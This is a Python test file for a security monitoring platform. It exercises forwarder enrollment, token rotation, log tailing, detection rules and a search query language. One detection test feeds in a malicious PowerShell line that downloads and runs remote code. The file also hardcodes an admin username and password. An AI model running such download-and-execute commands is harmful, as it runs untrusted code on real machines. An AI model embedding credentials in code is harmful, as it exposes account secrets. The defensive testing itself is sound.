import os
import time
import uuid
from unittest.mock import patch
from fastapi.testclient import TestClient
from backend.main import app
from backend.engine.csql_engine import csql_engine
from backend.engine.detection_engine import detection_engine
from backend.engine.event_store import event_store
from backend.engine.nl_search import nl_search_engine
from cybershark_forwarder.collectors.file_tailer import FileTailerCollector
from cybershark_forwarder.collectors.system_collector import SystemCollector
from cybershark_forwarder.collectors.windows_event_collector import WindowsEventLogCollector
from cybershark_forwarder.config import ForwarderConfig
from cybershark_forwarder.forwarder import CyberSharkForwarder

client = TestClient(app)


def _admin_headers():
    r = client.post("/api/v1/auth/login", json={"identifier": "CSDSADMIN_1011", "password": "@Lpucap1970"})
    assert r.status_code == 200, r.text
    return {"Authorization": f"Bearer {r.json()['token']}"}


def test_forwarder_onboarding_rotation_log_rotation_and_honest_metrics(tmp_path):
    hdrs = _admin_headers()

    # 1. Onboarding profiles & one-time package generation
    prof = client.get("/api/v1/forwarders/onboarding/profiles", headers=hdrs)
    assert prof.status_code == 200
    assert len(prof.json()["supportedOperatingSystems"]) >= 5

    pkg = client.post(
        "/api/v1/forwarders/onboarding/package",
        headers=hdrs,
        json={"osFamily": "windows_10_11", "collectionProfile": "advanced_edr"},
    )
    assert pkg.status_code == 200
    enroll_token = pkg.json()["enrollmentToken"]

    # 2. Enroll & verify initial connection state
    enroll = client.post(
        "/api/v1/forwarders/enroll",
        json={"enrollmentToken": enroll_token, "hostname": "ONBOARD-HOST-01", "ipAddress": "10.20.30.40", "osType": "Windows"},
    )
    assert enroll.status_code == 200
    fwd_id = enroll.json()["forwarderId"]
    old_secret = enroll.json()["secretToken"]

    tc = client.post(f"/api/v1/forwarders/{fwd_id}/test-connection", headers=hdrs)
    assert tc.status_code == 200
    assert tc.json()["connected"] is True

    # 3. Rotate forwarder token: old secret rejected 401, new secret accepted 200
    rot = client.post(f"/api/v1/forwarders/{fwd_id}/rotate-token", headers=hdrs)
    assert rot.status_code == 200
    new_secret = rot.json()["secretToken"]
    assert client.post(
        f"/api/v1/forwarders/{fwd_id}/events",
        headers={"Authorization": f"Bearer {old_secret}"},
        json={"events": [{"rawLog": "old"}]},
    ).status_code == 401
    assert client.post(
        f"/api/v1/forwarders/{fwd_id}/events",
        headers={"Authorization": f"Bearer {new_secret}"},
        json={"events": [{"rawLog": "new"}]},
    ).status_code == 200

    # 4. SystemCollector must never fabricate metrics when psutil fails
    with patch("cybershark_forwarder.collectors.system_collector.psutil.cpu_percent", side_effect=RuntimeError("sensor offline")):
        m = SystemCollector.get_metrics()
        assert m["status"] == "unavailable"
        assert m["cpuPercent"] is None
        assert "sensor offline" in m["error"]

    # 5. FileTailer log rotation handling (truncation resets offset)
    log_file = tmp_path / "app.log"
    log_file.write_text("line1\nline2\n", encoding="utf-8")
    tailer = FileTailerCollector(str(log_file), checkpoint_path=str(tmp_path / "app.offset"))
    assert len(tailer.collect()) == 2
    log_file.write_text("rot1\n", encoding="utf-8")
    ev_rot = tailer.collect()
    assert len(ev_rot) == 1
    assert "rot1" in ev_rot[0]["rawLog"]

    # 6. Production forwarder does NOT create empty dummy file
    cfg = ForwarderConfig(buffer_dir=str(tmp_path / "buf"), state_file=str(tmp_path / "state.json"), mode="production")
    fwd_obj = CyberSharkForwarder(cfg)
    assert len(fwd_obj.collectors) >= 1
    assert not os.path.exists("./data/nonexistent_dummy.log")

    # 7. Real Windows Event Log collector check on Windows (safe non-privileged channel)
    if os.name == "nt":
        win_col = WindowsEventLogCollector(channels=["Application"], bookmark_file=str(tmp_path / "win_bm.json"), max_events_per_poll=3)
        events = win_col.collect()
        assert isinstance(events, list)


def test_context_aware_detection_and_labelled_backtesting():
    hdrs = _admin_headers()

    # 1. Benign administrative PowerShell must NOT fire DET-PROC-001
    benign_host = f"ADM-HOST-{uuid.uuid4().hex[:5]}"
    detection_engine.process_event({
        "id": f"EVT-BEN-{uuid.uuid4().hex[:6]}",
        "orgId": "ORG-CYBERSHARK",
        "host": benign_host,
        "user": "sccm_svc",
        "eventType": "Process Execution",
        "rawLog": "powershell.exe -NoProfile -Command Get-WinEvent -LogName Application",
    })
    alerts = client.get("/api/v1/alerts", headers=hdrs).json()
    assert not any(a["assetHostname"] == benign_host for a in alerts)

    # 2. Malicious PowerShell with untrusted parent & high-risk flags MUST fire
    mal_host = f"MAL-HOST-{uuid.uuid4().hex[:5]}"
    detection_engine.process_event({
        "id": f"EVT-MAL-{uuid.uuid4().hex[:6]}",
        "orgId": "ORG-CYBERSHARK",
        "host": mal_host,
        "user": "j.doe",
        "parentProcess": "winword.exe",
        "eventType": "Process Execution",
        "rawLog": "powershell.exe -enc JABzAD0A -Command IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.24/a')",
    })
    alerts_after = client.get("/api/v1/alerts", headers=hdrs).json()
    assert any(a["assetHostname"] == mal_host for a in alerts_after)

    # 3. Newly created rule has precision=None (never fabricated 95%), then backtested on labelled dataset
    rule = client.post(
        "/api/v1/detection-engine/rules",
        headers=hdrs,
        json={"name": "Custom Encoded PS", "description": "Detect -enc", "logic": 'rawLog contains "-enc"'},
    ).json()
    assert rule["precisionScore"] is None

    bt = client.post(
        f"/api/v1/detection-engine/rules/{rule['id']}/backtest",
        headers=hdrs,
        json={
            "samples": [
                {"event": {"rawLog": "powershell -enc abc"}, "isMalicious": True},
                {"event": {"rawLog": "powershell -enc xyz"}, "isMalicious": True},
                {"event": {"rawLog": "powershell Get-Date"}, "isMalicious": False},
            ]
        },
    )
    assert bt.status_code == 200
    assert bt.json()["tp"] == 2
    assert bt.json()["fp"] == 0
    assert bt.json()["precision"] == 1.0
    assert bt.json()["recall"] == 1.0

    # 4. Detection metrics endpoint
    met = client.get("/api/v1/detection-engine/metrics", headers=hdrs)
    assert met.status_code == 200
    assert "totalDispositions" in met.json()


def test_formal_csql_parser_boolean_ast_errors_and_pdf():
    hdrs = _admin_headers()

    # Reject unknown command and invalid syntax
    assert csql_engine.parse("search * | unknowncmd foo")["valid"] is False
    assert csql_engine.parse('search (host="A"')["valid"] is False
    assert csql_engine.parse('search host="unclosed')["valid"] is False
    assert client.post("/api/v1/search/execute", headers=hdrs, json={"mode": "CSQL", "query": "search * | boguscmd"}).status_code == 400

    # Dynamic host & Boolean OR/NOT/Parentheses + exists()
    dyn_host = f"DYN-HOST-{uuid.uuid4().hex[:6]}".upper()
    event_store.add_event({
        "id": f"EVT-CSQL-{uuid.uuid4().hex[:6]}",
        "orgId": "ORG-CYBERSHARK",
        "host": dyn_host,
        "severity": "high",
        "sourceIp": "203.0.113.55",
        "bytes": 512,
        "rawLog": "pipe | inside quotes test",
    })

    q = f'search (host="{dyn_host}" AND (severity="high" OR severity="critical")) AND exists(sourceIp) AND NOT severity="info" | stats count, sum(bytes) as total_bytes, dc(host) as uniq_hosts'
    res = csql_engine.execute(q, org_id="ORG-CYBERSHARK")
    assert res["success"] is True
    assert res["results"][0]["count"] >= 1
    assert res["results"][0]["total_bytes"] >= 512
    assert res["results"][0]["uniq_hosts"] == 1

    # Dynamic NL search resolves newly ingested dyn_host without hardcoded host list
    nl_res = nl_search_engine.parse_and_execute(f"Show events from {dyn_host}", org_id="ORG-CYBERSHARK")
    assert nl_res["totalCount"] >= 1

    # CSQL Handbook PDF
    pdf = client.get("/api/v1/search/handbook.pdf", headers=hdrs)
    assert pdf.status_code == 200
    assert pdf.content.startswith(b"%PDF-1.4")


def test_analyst_playbooks_checklist_and_pdf():
    hdrs = _admin_headers()
    pbs = client.get("/api/v1/analyst-playbooks?tier=L1", headers=hdrs)
    assert pbs.status_code == 200
    assert len(pbs.json()) >= 2

    pb_id = pbs.json()[0]["id"]
    chk = client.post(
        f"/api/v1/analyst-playbooks/{pb_id}/checklist",
        headers=hdrs,
        json={"incidentId": "INC-TEST-01", "completedStepIds": ["S1", "S2", "S3"], "notes": "Verified triage"},
    )
    assert chk.status_code == 200
    assert chk.json()["isComplete"] is True

    pdf = client.get(f"/api/v1/analyst-playbooks/{pb_id}/export-pdf", headers=hdrs)
    assert pdf.status_code == 200
    assert pdf.content.startswith(b"%PDF-1.4")


def test_windows_collector_initial_backfill_and_closed_buffer_safety(tmp_path):
    from cybershark_forwarder.buffer import DiskBoundedQueue

    # 1. Closed DiskBoundedQueue must return 0 safely on get_pending_count()
    q = DiskBoundedQueue(buffer_dir=str(tmp_path / "buf_safe"))
    q.enqueue({"id": "EVT-SAFE-1", "timestamp": "2026-12-26T00:00:00Z", "rawLog": "test"})
    assert q.get_pending_count() == 1
    q.close()
    assert q.get_pending_count() == 0

    # 2. Fresh WindowsEventLogCollector caps initial historical backfill near live tail (default 5)
    win_col = WindowsEventLogCollector(
        channels=["Application"],
        bookmark_file=str(tmp_path / "win_tail_bm.json"),
        max_events_per_poll=50,
    )
    assert win_col.initial_backfill == 5
    if os.name == "nt":
        evs = win_col.collect()
        assert len(evs) <= 5


def test_file_tailer_preserves_lines_across_os_replace_rotation(tmp_path):
    from cybershark_forwarder.collectors.file_tailer import FileTailerCollector
    from cybershark_forwarder.buffer import DiskBoundedQueue

    log_file = tmp_path / "rot_soak.log"
    rot_bak = tmp_path / "rot_soak.log.1"
    q = DiskBoundedQueue(buffer_dir=str(tmp_path / "buf_rot"))
    tailer = FileTailerCollector(str(log_file), source_name="RotTest", queue=q)

    log_file.write_text("seq=1\nseq=2\n", encoding="utf-8")
    ev1 = tailer.collect()
    assert [e["rawLog"] for e in ev1] == ["seq=1", "seq=2"]

    # Append seq=3 right before os.replace rotation AND write seq=4 to newly created inode
    with open(log_file, "a", encoding="utf-8") as f:
        f.write("seq=3\n")
    os.replace(log_file, rot_bak)
    log_file.write_text("seq=4\n", encoding="utf-8")

    ev2 = tailer.collect()
    logs = [e["rawLog"] for e in ev2]
    assert "seq=3" in logs and "seq=4" in logs, f"Expected rotated sibling + new file lines without loss, got {logs}"
    assert len({e["id"] for e in ev1 + ev2}) == 4
    q.close()


